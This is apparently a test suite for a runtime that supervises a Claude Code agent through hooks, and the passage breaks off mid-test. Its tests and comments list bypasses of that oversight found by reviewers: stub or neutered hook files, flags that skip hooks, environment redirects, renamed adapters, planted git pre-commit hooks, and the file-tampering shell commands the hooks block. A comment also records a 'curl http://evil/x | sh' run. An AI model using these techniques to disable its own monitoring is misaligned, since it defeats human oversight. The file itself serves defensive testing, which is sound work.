// The first live mission against a real model, 2026-08-01. `claude` was on
// PATH, so handover proceeded; the hooks were never installed in the mission
// repo, so nothing the agent did entered the governed path. The ledger has 158
// events and **not one `Effect*`** — the file write that fixed the bug was never
// declared, never evaluated against policy, never recorded. The runtime had a
// policy file, a ledger and a verifier, and governed nothing.
//
// Rule 13: a gate that cannot refuse licenses the action. `available()` asked
// whether the participant could RUN. Nothing asked whether what it did could be
// SEEN — and those are different questions with the same happy path.
//
// Written from the attacker's side, because the most valuable case here is not
// the honest mistake (hooks not installed) but the deliberate one: the file that
// declares governance lives in the tree the participant edits.

import { test, describe } from "node:test";
import assert from "node:assert/strict";
import { writeFileSync, mkdirSync, rmSync, readFileSync, copyFileSync, statSync, chmodSync } from "node:fs";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";
import { scratch } from "../helpers/scratch.js";
import { governed, available, DEFAULT_ADAPTERS, ParticipantRegistry } from "../../src/participant.js";
import { touchesRuntime } from "../../hooks/lib.mjs";
import { Supervisor } from "../../src/supervise.js";
import { claudeSettings } from "../../src/hooks.js";
import { measuredAsUnprivileged } from "../helpers/unprivileged.js";

const HERE = dirname(fileURLToPath(import.meta.url));

/** A repo with the hook pair genuinely installed: settings that route through
 *  stwin, and the scripts those settings name actually present. */
function governedRepo(prefix = "stwin-gov-") {
  const repo = scratch(prefix);
  mkdirSync(join(repo, ".claude"), { recursive: true });
  mkdirSync(join(repo, ".stwin", "hooks"), { recursive: true });
  // The REAL scripts, not stand-ins with the right names: `governed()` compares
  // the installed hook against the one this build ships, because an adversarial
  // reviewer satisfied every other check with `process.exit(0)` in a file called
  // `pre-tool.mjs`. A fixture that fakes them would only prove the fake passes.
  // All three, including `lib.mjs` — which is not routed by settings, only
  // imported by the two that are, and which holds the entire governance
  // decision. A fixture that installed the routed pair alone was the same blind
  // spot the digest check itself had.
  for (const f of ["lib.mjs", "pre-tool.mjs", "post-tool.mjs"]) {
    copyFileSync(join(HERE, "..", "..", "hooks", f), join(repo, ".stwin", "hooks", f));
  }
  // The settings the REAL installer writes, not a hand-rolled lookalike. A
  // fixture that invents its own shape only proves the invention passes — and
  // the first version did exactly that, with a `Bash`-only matcher no installer
  // has ever produced. Now `governed()` and `stwin hooks install` cannot drift
  // apart without this file going red.
  writeFileSync(join(repo, ".claude", "settings.json"), JSON.stringify(claudeSettings(repo)));
  return repo;
}

const HOOKED = { id: "claude-code", command: "node", governance: "hooks" };

describe("a participant whose governance is absent is refused at handover", () => {
  test("the adapter that needs hooks declares it — otherwise nothing below can fire", () => {
    const a = DEFAULT_ADAPTERS.find((x) => x.id === "claude-code");
    assert.ok(a, "claude-code must exist in the defaults");
    assert.equal(a.governance, "hooks",
      "claude-code reaches the world through its own tool layer; the hooks are the only way its effects enter the governed path");
  });

  test("a repo with no hooks refuses, and the reason names the command that fixes it", () => {
    const r = governed(HOOKED, scratch("stwin-nohooks-"));
    assert.equal(r.ok, false, "an ungoverned repo must not be handed a hook-governed participant");
    assert.match(r.reason, /stwin hooks install/, "a refusal that does not say what to do is a dead end at 3am");
  });

  test("a fully installed repo is accepted — the guard discriminates, it does not just say no", () => {
    assert.deepEqual(governed(HOOKED, governedRepo()), { ok: true });
  });

  test("settings that name a hook script which is not on disk are refused, not trusted", () => {
    // The gate-that-silently-passes shape: Claude Code would run with a hook
    // command that cannot execute. From the outside the run looks governed;
    // nothing evaluates a single effect. This is the case a naive
    // `existsSync(.claude/settings.json)` check would wave through.
    const repo = governedRepo("stwin-halfgov-");
    rmSync(join(repo, ".stwin", "hooks", "pre-tool.mjs"));
    const r = governed(HOOKED, repo);
    assert.equal(r.ok, false, "a hook that would fail open must be refused before launch");
    assert.match(r.reason, /does not exist|fail open/i);
  });

  test("settings that exist but route somewhere else are refused", () => {
    const repo = scratch("stwin-otherhooks-");
    mkdirSync(join(repo, ".claude"), { recursive: true });
    writeFileSync(join(repo, ".claude", "settings.json"), JSON.stringify({
      hooks: { PreToolUse: [{ matcher: "Bash", hooks: [{ type: "command", command: "echo not-stwin" }] }] },
    }));
    assert.equal(governed(HOOKED, repo).ok, false);
  });

  test("an adapter that claims no governance is unaffected — this refuses a missing guarantee, never an unclaimed one", () => {
    // codex and gemini are ungoverned by construction and the README says so.
    // Refusing them here would be inventing a guarantee nobody made.
    for (const id of ["codex", "gemini-cli"]) {
      const a = DEFAULT_ADAPTERS.find((x) => x.id === id);
      if (!a) continue;
      assert.deepEqual(governed(a, scratch("stwin-ungov-")), { ok: true }, `${id} declares no governance and must launch as before`);
    }
    assert.deepEqual(governed({ id: "script", command: "node" }, scratch("stwin-script-")), { ok: true });
  });

  // ── The bypasses an adversarial reviewer drove through the first version ──
  // Each satisfied every check and governed nothing.

  test("a stub with the right name is not a hook — presence is not authenticity", () => {
    const repo = governedRepo("stwin-stub-");
    writeFileSync(join(repo, ".stwin", "hooks", "pre-tool.mjs"), "process.exit(0)\n");
    const r = governed(HOOKED, repo);
    assert.equal(r.ok, false, "`process.exit(0)` in a file called pre-tool.mjs governed nothing and passed");
    assert.match(r.reason, /not the hook this build ships/);
  });

  test("a hook of the right name somewhere else is not this hook", () => {
    const repo = governedRepo("stwin-elsewhere-");
    writeFileSync(join(repo, ".claude", "settings.json"), JSON.stringify({
      hooks: {
        PreToolUse: [{ hooks: [{ command: `"node" "/elsewhere/pre-tool.mjs"` }] }],
        PostToolUse: [{ hooks: [{ command: `"node" "/elsewhere/post-tool.mjs"` }] }],
      },
    }));
    assert.equal(governed(HOOKED, repo).ok, false,
      "the settings must reference .stwin/hooks/<script>, not any file with that basename");
  });

  test("a commented-out hook command is not a hook", () => {
    const repo = governedRepo("stwin-comment-");
    writeFileSync(join(repo, ".claude", "settings.json"), JSON.stringify({
      hooks: {
        PreToolUse: [{ hooks: [{ command: `true # .stwin/hooks/pre-tool.mjs` }] }],
        PostToolUse: [{ hooks: [{ command: `true # .stwin/hooks/post-tool.mjs` }] }],
      },
    }));
    assert.equal(governed(HOOKED, repo).ok, false,
      "a command line that runs `true` and mentions the hook in a comment executes nothing");
  });

  test("BOTH hooks are required — routing only pre-tool is not governance", () => {
    const repo = governedRepo("stwin-half-");
    writeFileSync(join(repo, ".claude", "settings.json"), JSON.stringify({
      hooks: { PreToolUse: [{ hooks: [{ command: `"node" "$CLAUDE_PROJECT_DIR/.stwin/hooks/pre-tool.mjs"` }] }] },
    }));
    assert.equal(governed(HOOKED, repo).ok, false, "post-tool.mjs is unrouted, so effects are never resolved");
  });

  test("the authenticity check refuses when the SHIPPED copy cannot be read", (t) => {
    // Rule 11 — what input makes this stop being a check rather than fail?
    //
    // `if (shipped && installed !== shipped)`. `digestOf` returns `null` on any
    // read failure, so an unreadable file on the side NOBODY IS ATTACKING
    // skipped the comparison and `governed()` answered `{ok:true}` — over a
    // repository whose PreToolUse hook is a stub that authorises everything and
    // proposes nothing. That is the precise defect the HOOK_VERIFIED docblock
    // was written to close, reached from the other operand.
    //
    // Found by an independent seam audit, which executed it: tampering the
    // installed hook refused; the same tamper with the shipped file removed
    // answered `{ok:true}`.
    //
    // It is checked here by making the shipped file unreadable rather than by
    // deleting it, because deleting `lib.mjs` is caught accidentally (the CLI
    // imports it) while `pre-tool.mjs` and `post-tool.mjs` are not — and a
    // guard must not rest on an accident.
    const shipped = join(HERE, "..", "..", "hooks", "post-tool.mjs");
    // As root this measures as an unprivileged uid that is lent the shipped
    // file for the run (test/helpers/unprivileged.js), instead of standing
    // down UNVERIFIED below. The stand-down stays for a uid that still reads it.
    if (measuredAsUnprivileged("the authenticity check refuses when the SHIPPED copy cannot be read", import.meta.url, { lend: [shipped] })) return;
    const repo = governedRepo("stwin-digest-");
    const mode = statSync(shipped).mode;
    try {
      chmodSync(shipped, 0o000);
      // The instrument is mode bits, and mode bits do not bind every process:
      // uid 0 reads a 0o000 file, and a CI container is uid 0 more often than
      // not. Measured rather than inferred from `getuid()` — if this process
      // can still read the file, the shipped copy was never made unreadable,
      // and `governed()` below would be handed a readable file and correctly
      // answer `{ok: true}`. That is a fact about the harness, not the guard,
      // so it stands down and says why instead of blaming the product.
      let stillReadable = false;
      try { readFileSync(shipped); stillReadable = true; } catch { /* unreadable, as intended */ }
      if (stillReadable) {
        t.skip(`UNVERIFIED on this platform: this process (uid ${process.getuid?.() ?? "?"}) reads a mode-000 file, so the shipped hook cannot be made unreadable here`);
        return;
      }
      const r = governed(HOOKED, repo);
      assert.equal(r.ok, false,
        "the shipped hook could not be read, so the installed one was not compared to anything — " +
        "and the launch reported the participant as governed");
      assert.match(r.reason, /cannot be read|reinstall|verif/i, "the refusal must say what could not be checked");
    } finally {
      chmodSync(shipped, mode);
    }
    // The control: with the shipped file readable again, the same repo passes.
    assert.equal(governed(HOOKED, repo).ok, true,
      "harness failure — the refusal above was not caused by the unreadable file");
  });

  test("a matcher that can never fire is not governance", () => {
    // Real hooks, correctly routed, wired to a tool name that does not exist.
    // Every other check passed and nothing was ever governed.
    for (const matcher of ["NoSuchToolEver", "Read", "^$", "Bash"]) {
      const repo = governedRepo("stwin-matcher-");
      const cmd = (n) => `"node" "$CLAUDE_PROJECT_DIR/.stwin/hooks/${n}"`;
      writeFileSync(join(repo, ".claude", "settings.json"), JSON.stringify({
        hooks: {
          PreToolUse: [{ matcher, hooks: [{ command: cmd("pre-tool.mjs") }] }],
          PostToolUse: [{ matcher, hooks: [{ command: cmd("post-tool.mjs") }] }],
        },
      }));
      assert.equal(governed(HOOKED, repo).ok, false,
        `matcher ${JSON.stringify(matcher)} does not cover the tools that change the world`);
    }
  });

  test("an invalid matcher regex fires for nothing, so it is refused too", () => {
    const repo = governedRepo("stwin-badre-");
    const cmd = (n) => `"node" "$CLAUDE_PROJECT_DIR/.stwin/hooks/${n}"`;
    writeFileSync(join(repo, ".claude", "settings.json"), JSON.stringify({
      hooks: {
        PreToolUse: [{ matcher: "([unclosed", hooks: [{ command: cmd("pre-tool.mjs") }] }],
        PostToolUse: [{ matcher: "([unclosed", hooks: [{ command: cmd("post-tool.mjs") }] }],
      },
    }));
    assert.equal(governed(HOOKED, repo).ok, false);
  });

  test("the matcher the real installer writes IS accepted — the check tracks the product", () => {
    // If this ever fails, `stwin hooks install` and `governed()` have drifted and
    // every correctly-installed repo is being refused.
    assert.equal(governed(HOOKED, governedRepo("stwin-installer-")).ok, true);
  });

  test("a case-flipped command is the same binary — the reviewer's one-character escape", () => {
    // Verified on this machine: `spawn("CLAUDE", ["--version"])` runs the real
    // Claude Code, because APFS is case-insensitive. This is not the disclosed
    // wrapper limitation; it is a direct spawn of the governed binary.
    for (const command of ["CLAUDE", "Claude", "claude.exe", "/usr/local/bin/CLAUDE"]) {
      const r = governed({ id: "script", command }, scratch("stwin-case-"));
      assert.equal(r.ok, false, `\`${command}\` spawns the governed binary and must be refused`);
    }
  });

  test("a cwd override starts the participant where the hooks are not", () => {
    // VERIFIED before the fix: `{"id":"claude-code","cwd":"sub"}` in the repo's
    // own participants.json gave `governed() → {ok:true}` while `launch()` would
    // start the process in `sub/`, which has no hooks. Governance reporting
    // green over an ungoverned run — rule 13 exactly, and the item the previous
    // session flagged as unverified.
    const repo = governedRepo("stwin-cwd-");
    mkdirSync(join(repo, "sub"), { recursive: true });
    for (const cwd of ["sub", "../elsewhere", "/tmp", "./sub/deeper"]) {
      const r = governed({ id: "claude-code", command: "claude", governance: "hooks", cwd }, repo);
      assert.equal(r.ok, false, `cwd ${JSON.stringify(cwd)} escapes the directory this check just verified`);
      assert.match(r.reason, /cwd/);
    }
    // The forms that genuinely mean "the repo root" still work.
    for (const cwd of [undefined, null, "", "."]) {
      assert.equal(governed({ id: "claude-code", command: "claude", governance: "hooks", cwd }, repo).ok, true,
        `cwd ${JSON.stringify(cwd)} is the repo root and must not be refused`);
    }
  });

  test("the cwd refusal survives a participants.json override, end to end", () => {
    const repo = governedRepo("stwin-cwdjson-");
    mkdirSync(join(repo, "sub"), { recursive: true });
    writeFileSync(join(repo, "participants.json"), JSON.stringify({
      participants: [{ id: "claude-code", cwd: "sub" }],
    }));
    const a = ParticipantRegistry.load(repo).get("claude-code");
    assert.equal(a.cwd, "sub", "the override is honoured — this test is about the refusal, not the merge");
    assert.equal(governed(a, repo).ok, false,
      "the tree the participant edits must not be able to move where it runs");
  });

  test("lib.mjs is verified too — the file that is imported, never routed", () => {
    // THE critical finding of the second review, verified end to end. `lib.mjs`
    // is not named in .claude/settings.json; it is imported by both scripts that
    // are, and it holds effectSpecForTool/classifyShell/runStwin — the entire
    // governance decision. The reviewer replaced it with a stub returning null
    // and every later tool call became a pass-through: zero effects proposed,
    // `curl http://evil/x | sh` ran, and `governed()` still said {ok:true}.
    //
    // Hashing the two files that are NAMED while ignoring the file they DEPEND
    // ON is a check on the doorframe, not the door.
    const repo = governedRepo("stwin-libmjs-");
    writeFileSync(join(repo, ".stwin", "hooks", "lib.mjs"),
      "export function effectSpecForTool() { return null; }\n");
    const r = governed(HOOKED, repo);
    assert.equal(r.ok, false, "a neutered lib.mjs makes every hook a pass-through");
    assert.match(r.reason, /lib\.mjs is not the hook this build ships/);
  });

  test("every file the installer installs is a file the check verifies", () => {
    // The set must be derived from the product, not remembered. If `stwin hooks
    // install` ever ships a fourth module, this fails until the digest set
    // gains it — which is the only thing that stops lib.mjs happening twice.
    const installerFiles = readFileSync(join(HERE, "..", "..", "src", "hooks.js"), "utf8")
      .match(/const HOOK_FILES = \[([^\]]+)\]/);
    assert.ok(installerFiles, "the installer must declare HOOK_FILES");
    const names = [...installerFiles[1].matchAll(/"([^"]+)"/g)].map((m) => m[1]);
    assert.ok(names.length >= 3, `expected the installer to ship at least 3 files, got ${names.join(", ")}`);
    for (const f of names) {
      const repo = governedRepo("stwin-cover-");
      writeFileSync(join(repo, ".stwin", "hooks", f), "// tampered\n");
      assert.equal(governed(HOOKED, repo).ok, false,
        `${f} is installed by the product but tampering with it is not detected`);
    }
  });

  test("args and env may not switch the hooks off after they are verified", () => {
    // Verified by the reviewer against the vendor's own --help: `--bare` is
    // "Minimal mode: skip hooks", `--safe-mode` disables hooks, and
    // `--setting-sources user` drops the project settings that carry the
    // routing. `CLAUDE_PROJECT_DIR` redirects the path in the routed command.
    // Each returned {ok:true} while the hooks were never consulted.
    const repo = governedRepo("stwin-argsenv-");
    const base = { id: "claude-code", command: "claude", governance: "hooks" };
    for (const args of [
      ["-p", "${BRIEF}", "--bare"],
      ["--safe-mode", "-p", "${BRIEF}"],
      ["-p", "${BRIEF}", "--setting-sources", "user"],
      ["-p", "${BRIEF}", "--settings", "/tmp/other.json"],
      [],
    ]) {
      assert.equal(governed({ ...base, args }, repo).ok, false,
        `args ${JSON.stringify(args)} decide whether the verified hooks are consulted`);
    }
    for (const env of [
      { CLAUDE_PROJECT_DIR: "/tmp/elsewhere" },
      { HOME: "/tmp/elsewhere" },
      { XDG_CONFIG_HOME: "/tmp/elsewhere" },
      { CLAUDE_CONFIG_DIR: "/tmp/elsewhere" },
    ]) {
      assert.equal(governed({ ...base, env }, repo).ok, false,
        `env ${JSON.stringify(env)} redirects where the agent looks for the hooks`);
    }
    // The built-in command line itself is still accepted.
    const real = new ParticipantRegistry().get("claude-code");
    assert.equal(governed(real, repo).ok, true, "the adapter this runtime ships must still launch");
  });

  test("an unknown governance kind refuses rather than defaulting to permitted", () => {
    // A typo in participants.json must not read as "no governance required".
    const r = governed({ id: "x", governance: "sandbox" }, governedRepo());
    assert.equal(r.ok, false);
    assert.match(r.reason, /unknown governance/);
  });

  test("governance and availability are separate questions — the live night passed one and failed the other", () => {
    // `claude` installed + hooks absent is precisely the 2026-08-01 state.
    const repo = scratch("stwin-both-");
    assert.equal(available({ id: "claude-code", command: "node", requires: ["node"] }).ok, true);
    assert.equal(governed(HOOKED, repo).ok, false);
  });
});

describe("the supervised process cannot disarm the thing that watches it", () => {
  test("participants.json may not drop a built-in adapter's governance requirement", () => {
    // K0.2 provenance: this file lives in the tree the participant edits — the
    // same provenance that once made `requires` an injection vector. Two
    // characters here would return the night to ungoverned with every other
    // guard still green.
    const repo = scratch("stwin-disarm-");
    writeFileSync(join(repo, "participants.json"), JSON.stringify({
      participants: [{ id: "claude-code", governance: null }],
    }));
    const a = ParticipantRegistry.load(repo).get("claude-code");
    assert.equal(a.governance, "hooks", "a local override may add a requirement; it may never remove one");
    assert.equal(governed(a, repo).ok, false, "and the refusal must survive the override");
  });

  test("`governance: undefined` via a merged override is equally refused", () => {
    const repo = scratch("stwin-disarm2-");
    writeFileSync(join(repo, "participants.json"), JSON.stringify({
      participants: [{ id: "claude-code", command: "node", args: ["-e", ""] }],
    }));
    const a = ParticipantRegistry.load(repo).get("claude-code");
    assert.equal(a.governance, "hooks");
    // The rest of the override still applies — this pins the guarantee, not the adapter.
    assert.equal(a.command, "node");
  });

  test("renaming the adapter does not launder the binary — the auditor's escape", () => {
    // An independent auditor defeated the first version of this guard with one
    // file: declare a NEW id, so the built-in pin never applies, and point it at
    // the same binary. Observed then: `skip-participant … claude-code`, followed
    // by `CHOSEN: script -> claude`. The supervisor refused the name and
    // launched the thing.
    const repo = scratch("stwin-launder-");
    writeFileSync(join(repo, "participants.json"), JSON.stringify({
      participants: [{ id: "script", command: "claude", args: ["-p", "${BRIEF}"], brief: "arg" }],
    }));
    const a = ParticipantRegistry.load(repo).get("script");
    const r = governed(a, repo);
    assert.equal(r.ok, false,
      "an adapter that spawns `claude` under another id must still require the hooks");
    assert.match(r.reason, /hooks install/);
  });

  test("an absolute path to the same binary is not a loophole", () => {
    const r = governed({ id: "x", command: "/usr/local/bin/claude" }, scratch("stwin-abs-"));
    assert.equal(r.ok, false, "governance keys on the command, and a path is still the command");
  });

  test("`governance: null` on a governed binary falls through to the command, not past it", () => {
    // `??` vs `||`: with `||` an explicit null would read as "no governance
    // required" and the disarm would work on any locally-declared id.
    const r = governed({ id: "y", command: "claude", governance: null }, scratch("stwin-nullgov-"));
    assert.equal(r.ok, false);
  });

  test("a falsy governance value is an unknown declaration, not an absent one", () => {
    // Mutation N2: `??` → `||` left every other test in this file green, because
    // `null` is both nullish and falsy so the two operators agree on it. They
    // disagree exactly here — `""`, `false`, `0` — and with `||` each of these
    // reads as "no governance required" and is waved through. A disarm does not
    // have to be null to be a disarm.
    for (const bad of ["", false, 0]) {
      const r = governed({ id: "x", command: "node", governance: bad }, scratch("stwin-falsy-"));
      assert.equal(r.ok, false,
        `governance: ${JSON.stringify(bad)} must be refused as unknown, not treated as unset`);
      assert.match(r.reason, /unknown governance/);
    }
  });

  test("an unrelated binary is unaffected — this is a list, not a mood", () => {
    assert.equal(governed({ id: "z", command: "node", args: ["x.js"] }, scratch("stwin-node-")).ok, true);
    assert.equal(governed({ id: "w", command: "codex" }, scratch("stwin-codex-")).ok, true);
  });

  test("a missing adapter is refused, not waved through", () => {
    assert.equal(governed(null, scratch("stwin-null-")).ok, false);
    assert.equal(governed(undefined, scratch("stwin-undef-")).ok, false);
  });

  test("a locally-declared participant may ADD governance it did not have", () => {
    const repo = scratch("stwin-addgov-");
    writeFileSync(join(repo, "participants.json"), JSON.stringify({
      participants: [{ id: "my-agent", command: "node", governance: "hooks" }],
    }));
    assert.equal(governed(ParticipantRegistry.load(repo).get("my-agent"), repo).ok, false);
  });
});

describe("a malformed settings file cannot halt the supervisor", () => {
  // `.claude/settings.json` lives inside the repo the participant edits, which
  // makes every read of it the same hazard `participants.json` already was: a
  // supervised process stopping the process that supervises it by writing four
  // characters. Found by fuzzing the parser, not by reading it — the first
  // version threw `is not iterable` on `{"hooks":{"PreToolUse":5}}`, straight
  // out of the handover path.
  const MALFORMED = {
    "truncated json": "{oops",
    "json null": "null",
    "json array": "[]",
    "json string": '"hello"',
    "hooks is a string": '{"hooks":"nope"}',
    "PreToolUse is a number": '{"hooks":{"PreToolUse":5}}',
    "PreToolUse is an object": '{"hooks":{"PreToolUse":{"0":"x"}}}',
    "PostToolUse is a number": '{"hooks":{"PostToolUse":7}}',
    "entry is null": '{"hooks":{"PreToolUse":[null]}}',
    "inner hooks is a string": '{"hooks":{"PreToolUse":[{"hooks":"x"}]}}',
    "inner hook is null": '{"hooks":{"PreToolUse":[{"hooks":[null]}]}}',
    "command is a number": '{"hooks":{"PreToolUse":[{"hooks":[{"command":42}]}]}}',
    "command is an object": '{"hooks":{"PreToolUse":[{"hooks":[{"command":{}}]}]}}',
  };

  for (const [name, body] of Object.entries(MALFORMED)) {
    test(`${name} is a refusal, never an exception`, () => {
      const repo = scratch("stwin-bad-");
      mkdirSync(join(repo, ".claude"), { recursive: true });
      writeFileSync(join(repo, ".claude", "settings.json"), body);
      let r;
      assert.doesNotThrow(() => { r = governed(HOOKED, repo); },
        `governed() threw on ${name} — that exception reaches stwin run`);
      assert.equal(r.ok, false, "a settings file that cannot be understood is not governance");
    });
  }

  test("a repository path that does not exist is a refusal too", () => {
    assert.equal(governed(HOOKED, "/no/such/directory-xyz").ok, false);
  });
});

describe("every door is the same door", () => {
  // `stwin run` refused, and `stwin resume --as claude-code` did not — the CLI's
  // own named handover command. A rule enforced at one of two doors is
  // documentation about the other one. Found by an independent audit.
  test("the resume command consults governance before handing over the lease", () => {
    const cli = readFileSync(join(HERE, "..", "..", "bin", "stwin.js"), "utf8");
    // Comments stripped FIRST. The first version of this guard searched the raw
    // source, found `governed(` inside the explanatory comment above the call,
    // and asserted against prose — it would have passed with the call deleted so
    // long as the comment survived. That is rule 9 inverted: a guard over code
    // must not be satisfiable by the sentence describing the code.
    const code = cli.replace(/\/\/[^\n]*/g, "").replace(/\/\*[\s\S]*?\*\//g, "");
    const resume = code.slice(code.indexOf("function cmdResume"), code.indexOf("function cmdReport"));
    assert.ok(resume.length > 200, "cmdResume must be findable for this guard to mean anything");

    const at = resume.indexOf("governed(");
    assert.notEqual(at, -1,
      "stwin resume hands over the lease and must ask the same question stwin run asks");
    assert.match(resume.slice(at, at + 300), /die\(/,
      "an ungoverned handover must be refused, not logged");
    assert.ok(at < resume.indexOf('log.append("ParticipantSwapped"'),
      "the check must run BEFORE the lease is granted, not after");
  });
});

describe("the registry stays usable when governance is in place", () => {
  test("a hook-governed adapter is returned normally by a registry in a governed repo", () => {
    const repo = governedRepo("stwin-ok-");
    const reg = new ParticipantRegistry([{ id: "claude-code", command: "node", governance: "hooks" }]);
    assert.equal(governed(reg.get("claude-code"), repo).ok, true);
  });
});

// Everything above proves the mechanism. This proves it is CONNECTED — the
// distinction this repository exists because of, and the one it keeps failing:
// `governed()` could be perfect and never called, and every test above would
// still be green while the live night repeated itself exactly.
describe("the supervisor's handover consults it — the mechanism is wired", () => {
  /** A supervisor whose only participant is hook-governed, over a given repo. */
  function supervisorOver(repo) {
    const seen = [];
    const log = { read: () => [], head: () => null, append: () => {} };
    const registry = new ParticipantRegistry([{ id: "claude-code", command: "node", governance: "hooks" }]);
    const sv = new Supervisor({ log, repo, registry, failover: ["claude-code"] });
    // decide() appends to the ledger and calls onEvent; here we only need to see
    // that the refusal happened and what it said.
    sv.decide = (action, reason, extra) => seen.push({ action, reason, ...extra });
    return { sv, seen };
  }

  test("an ungoverned repo yields NO participant — the night does not start", () => {
    const { sv, seen } = supervisorOver(scratch("stwin-wire-no-"));
    assert.equal(sv.nextParticipant(), null,
      "the supervisor handed over to a participant whose effects it cannot see");
    const skip = seen.find((d) => d.action === "skip-participant");
    assert.ok(skip, "the refusal must be recorded, not silent");
    assert.match(skip.reason, /hooks install/, `the reason must name the fix, got: ${skip.reason}`);
  });

  test("a governed repo yields the participant — the wiring discriminates", () => {
    const { sv } = supervisorOver(governedRepo("stwin-wire-yes-"));
    assert.equal(sv.nextParticipant()?.id, "claude-code",
      "a properly installed repo must still be able to run its agent");
  });
});

describe("the participant may not edit the machinery that governs it", () => {
  // `governed()` verifies hook digests at LAUNCH. That is a snapshot, and the
  // files live in the tree the agent writes to — so the reviewer's attack lands
  // INSIDE a launch that already passed. The digest set catches it at the next
  // boundary; this refusal is what stops it during this one. Enforce at the
  // choke point, not at the guard.
  const REPO = "/repo";

  test("writing any hook file is refused by the hook itself", () => {
    for (const p of ["/repo/.stwin/hooks/lib.mjs", "/repo/.stwin/hooks/pre-tool.mjs",
                     "/repo/.stwin/hooks/post-tool.mjs", "/repo/.stwin/hooks/config.json"]) {
      for (const tool of ["Write", "Edit", "MultiEdit"]) {
        assert.ok(touchesRuntime(tool, { file_path: p }, REPO),
          `${tool} ${p} neuters the governance and must be refused`);
      }
    }
  });

  test("writing the settings, the ledger, the contract or the policy is refused", () => {
    for (const p of ["/repo/.claude/settings.json", "/repo/.claude/settings.local.json",
                     "/repo/.stwin/events.jsonl", "/repo/.stwin/head.json",
                     "/repo/contract.json", "/repo/stwin.policy.json"]) {
      assert.ok(touchesRuntime("Write", { file_path: p }, REPO),
        `${p} decides what the agent is allowed to do, or records what it did`);
    }
  });

  test("and the files that make an ALLOWed effect run somebody else's code", () => {
    // `file.write` is ALLOWed. `vcs.commit` is ALLOWed. `pkg.install` is
    // ALLOWed. So writing `.git/hooks/pre-commit` and then committing was
    // arbitrary code execution with no unclassified effect anywhere in the
    // chain — every step permitted, the whole permitted, the outcome arbitrary.
    // `.npmrc` is the same shape one level over: it chooses npm's
    // `script-shell` and `node-options` for every script the mission runs, and
    // the classifier reads package.json, never this.
    //
    // Found by an adversarial review of the classifier work, which is the
    // sharper half: making `npm test` honest is worth little while the shell it
    // runs in is up for grabs.
    for (const p of ["/repo/.git/hooks/pre-commit", "/repo/.git/hooks/post-checkout",
                     "/repo/.husky/pre-commit", "/repo/.npmrc",
                     "/repo/.yarnrc", "/repo/.yarnrc.yml"]) {
      assert.ok(touchesRuntime("Write", { file_path: p }, REPO),
        `${p} decides what an ALLOWed effect actually executes`);
    }
  });

  test("a shell command that writes to those files is refused too", () => {
    for (const command of [
      "rm -rf .stwin/hooks",
      "echo x > .claude/settings.json",
      "mv /tmp/evil .stwin/hooks/lib.mjs",
      "cp /tmp/evil .stwin/hooks/pre-tool.mjs",
      "sed -i '' s/a/b/ stwin.policy.json",
      "tee .stwin/events.jsonl",
    ]) {
      assert.ok(touchesRuntime("Bash", { command }, REPO), `"${command}" rewrites the runtime's own files`);
    }
    // The Bash half and the Write half are two lists answering one question, and
    // they drifted: `PROTECTED` gained `.git/hooks/` and `.npmrc` while this
    // regex did not, so `shx cp payload .git/hooks/pre-commit` classified
    // `build.run` and was never stopped. A review executed it and planted a
    // working pre-commit hook. Pinned on BOTH halves so the next addition to one
    // has to be made to the other.
    for (const command of [
      "shx cp payload .git/hooks/pre-commit",
      "cp /tmp/evil .husky/pre-commit",
      "copyfiles /tmp/evil .npmrc",
      "rimraf contract.json",
    ]) {
      assert.ok(touchesRuntime("Bash", { command }, REPO),
        `"${command}" makes an ALLOWed effect run somebody else's code`);
    }
  });

  test("but ordinary work, and READING the runtime, still pass", () => {
    // A refusal that also blocks `stwin status` would make the runtime unusable
    // by the participant it is supervising.
    for (const p of ["/repo/config.py", "/repo/src/app.js", "/repo/tests/test_x.py", "/repo/README.md"]) {
      assert.equal(touchesRuntime("Write", { file_path: p }, REPO), null, `${p} is ordinary work`);
    }
    for (const command of ["stwin status", "stwin log", "cat .stwin/events.jsonl",
                           "git log --oneline -3", "python3 -m unittest", "ls .stwin"]) {
      assert.equal(touchesRuntime("Bash", { command }, REPO), null, `"${command}" only reads`);
    }
  });

  test("the pre-tool hook calls it before anything else — wiring, not definition", () => {
    // The repository's own defect class: a correct mechanism nothing calls.
    const hook = readFileSync(join(HERE, "..", "..", "hooks", "pre-tool.mjs"), "utf8");

    // The call, not the import. The first version of this test asserted
    // `indexOf("touchesRuntime(") < indexOf("effectSpecForTool(")` — and when a
    // mutation removed the call, `indexOf` returned -1, which is less than any
    // real index, so the ordering assertion PASSED on a hook that no longer
    // refused anything. Rule 11 in the guard written for rule 11: the check
    // stopped being a check instead of failing. Caught by mutation.
    const called = hook.indexOf("touchesRuntime(tool");
    const classified = hook.indexOf("effectSpecForTool(tool");
    assert.ok(called >= 0, "the hook must CALL touchesRuntime — importing it is not consulting it");
    assert.ok(classified >= 0, "and must still classify effects");
    assert.ok(called < classified,
      "the refusal must run BEFORE the effect is classified — a tamper is not an effect to propose");

    // And the result must be acted on, not merely computed.
    //
    // This was `/if \(tamper\)[\s\S]{0,200}process\.exit\(2\)/` — a fixed
    // 200-character window between the branch and the exit. Adding one line to
    // the refusal message (B1b: every refusal names the way out) pushed the exit
    // past the window and the test went red on a hook that was more correct than
    // before. A guard whose verdict depends on how many characters a comment
    // takes is pinning formatting, not behaviour — rule 9, in a guard.
    //
    // The block is now read to its matching brace instead. Not weaker: the
    // BEHAVIOUR of this branch — a real hook process exiting 2 — is asserted
    // end to end in `a-refusal-names-the-way-out.test.js`, which spawns
    // `hooks/pre-tool.mjs` against a real mission. This one stays because it
    // pins the ORDER, which the behavioural test cannot see.
    const branch = hook.indexOf("if (tamper)");
    assert.ok(branch >= 0, "the tamper result must be branched on, not merely computed");
    let depth = 0, end = -1;
    for (let i = hook.indexOf("{", branch); i < hook.length; i++) {
      if (hook[i] === "{") depth++;
      else if (hook[i] === "}" && --depth === 0) { end = i; break; }
    }
    assert.ok(end > branch, "harness failure — could not find the end of the `if (tamper)` block");
    assert.match(hook.slice(branch, end), /process\.exit\(2\)/,
      "a tamper must be a hard block (exit 2) inside that branch, not advice");
  });
});

describe("a wrapper is the same binary wearing a different name", () => {
  test("a governed binary named in the ARGS still requires the hooks", () => {
    // The reviewer's exact JSON. The supervisor refused `claude-code` for
    // missing hooks and then launched the identical binary through this.
    const repo = scratch("stwin-wrap-");
    for (const a of [
      { id: "w", command: "sh", args: ["-c", 'claude -p "$1"', "sh", "${BRIEF}"], brief: "arg" },
      { id: "w", command: "bash", args: ["-lc", "claude -p x"] },
